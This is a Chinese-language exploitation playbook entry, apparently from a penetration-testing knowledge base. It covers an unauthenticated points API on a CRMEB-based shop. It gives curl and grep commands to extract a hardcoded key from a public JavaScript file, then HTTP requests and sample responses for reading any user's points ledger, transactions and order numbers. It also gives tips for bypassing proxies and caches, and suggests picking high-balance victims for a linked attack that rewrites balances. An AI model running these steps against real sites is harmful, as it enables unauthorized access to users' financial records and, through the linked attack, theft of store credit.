# /score/api.php：硬编码 key 免登录读取任意 uid 积分总账与流水

## 0. 一句话

积分模块没有服务端会话身份，鉴权 = `query 参数 uid + key`。`uid` 由请求方任意给，`key` 是全局静态常量、明文写在**无需登录**的前端 JS 里。未登录即可读任意 uid 的积分总账、消费/佣金汇总与逐条积分流水（含订单号）。

- 入口：`https://<target>/score/api.php`
- key 位置：`https://<target>/static/js/zhc-points-gate.js` 中的 `var KEY = '<REDACTED>';`
- 认证反证：不带 `key` → `{"code":401,"message":"请先登录"}`

> 与同库条目 `zhc-score-api-uid-key-hardcoded-unauth-points-write`（599）同根因：599 记录写侧（convert / coupon_rollback），本条记录读侧（总账 + 流水）。检索时两条互补。

## 1. 前置条件

- CRMEB 系二开电商，存在自研 `/score/` 模块；
- 前端有 `zhc-points-gate.js` 一类无需登录即可访问的积分面板脚本；
- 无需任何账号、Cookie、Token、Authorization；
- 建议 `curl --noproxy '*'` 直连；必要时 `--resolve <host>:443:<IP>`。

## 2. 取 key

```bash
T=https://<target>
curl -sS --noproxy '*' "$T/static/js/zhc-points-gate.js" | grep -oE "var KEY *= *'[^']+'"
curl -sS --noproxy '*' "$T/static/js/zhc-points-gate.js" | grep -nE "score/api|action=|uid="
```
本条目按脱敏规则不保存 key 原值，复现时从目标 JS 现取。

## 3. 请求

### 3.1 默认分支（不带 action）

```http
GET /score/api.php?uid=<victim_uid>&key=<KEY> HTTP/1.1
Host: <target>
```

```json
HTTP 200
{"code":0,"message":"success","data":{
  "uid":1036,
  "score":{"total_points":17949.99,"locked":17900,"released":49.99,"usable_coupon":450.01,"integral":10},
  "summary":{"consume_amount":20000,"commission_points":49.99,...},
  "list":[{"id":404,"type":"抵扣券回转","amount":0.01,"order_sn":"CR2026111007193301036",...}]
}}
```

### 3.2 action=consume

```http
GET /score/api.php?action=consume&page=1&page_size=3&uid=<victim_uid>&key=<KEY> HTTP/1.1
Host: <target>
```

```json
HTTP 200
{"code":0,"message":"success","data":{
  "uid":1036,
  "summary":{"consume_points":17900,"consume_gift":17900,"consume_amount":20000,"commission_points":49.99,...},
  "list":[{"serial_no":"PPL00000033","type":"消费赠送","consume_gift":18000,...}]
}}
```

### 3.3 阴性对照

```http
GET /score/api.php?action=consume&page=1&page_size=5&uid=<victim_uid> HTTP/1.1
```
```json
HTTP 200 {"code":401,"message":"请先登录","data":null}
```

### 3.4 换 uid

把 `uid` 换成另一个已存在的用户，同样 `code:0` 并返回该用户数据（本目标实测多账号均成功）。

## 4. 判据

1. 不带 key → `code:401`；带 key → `code:0`，说明 key 就是全部门禁；
2. 返回的 `uid` 与请求参数一致，且可用两个不同 uid 分别取到各自数据 → 对象由请求方指定，不是会话绑定；
3. 流水字段含 `order_sn` / `serial_no` / 类型 / 金额 / 时间，属真实业务数据（对照：不存在路径返回 616B iframe 壳，不是业务 JSON）；
4. 全程无 Cookie / Authorization / X-Token → 未授权读取成立。

## 5. 失败常见原因

- `{"code":401,"message":"请先登录"}`：key 取自别的模块 / key 已轮换 / 参数名不是 `key`。先去 JS 里 grep 调用点，不要猜。
- 返回一段 iframe 壳 HTML：路径不存在，检查模块前缀。
- `TLS handshake error` / 连接挂住：走代理链路不稳，改 `--noproxy '*'` 直连源站 IP（必要时 `--resolve`）。
- 缓存导致数据不变：加随机 query 或 `Cache-Control: no-cache`。

## 6. 边界与升级路径

- 本条只读：拿到总账/流水/订单号，可用于对账、定位高余额目标、为写侧测试选 uid。
- 写侧（可把积分/抵扣券余额改掉）见条目 599：同一 key 可调 `convert` / `coupon_rollback`。
- 未知 action 不报错而回退默认分支，说明路由分发较松；可进一步空 body POST 探测其他 action。
- 只读也要注意频率，批量遍历 uid 会触发风控。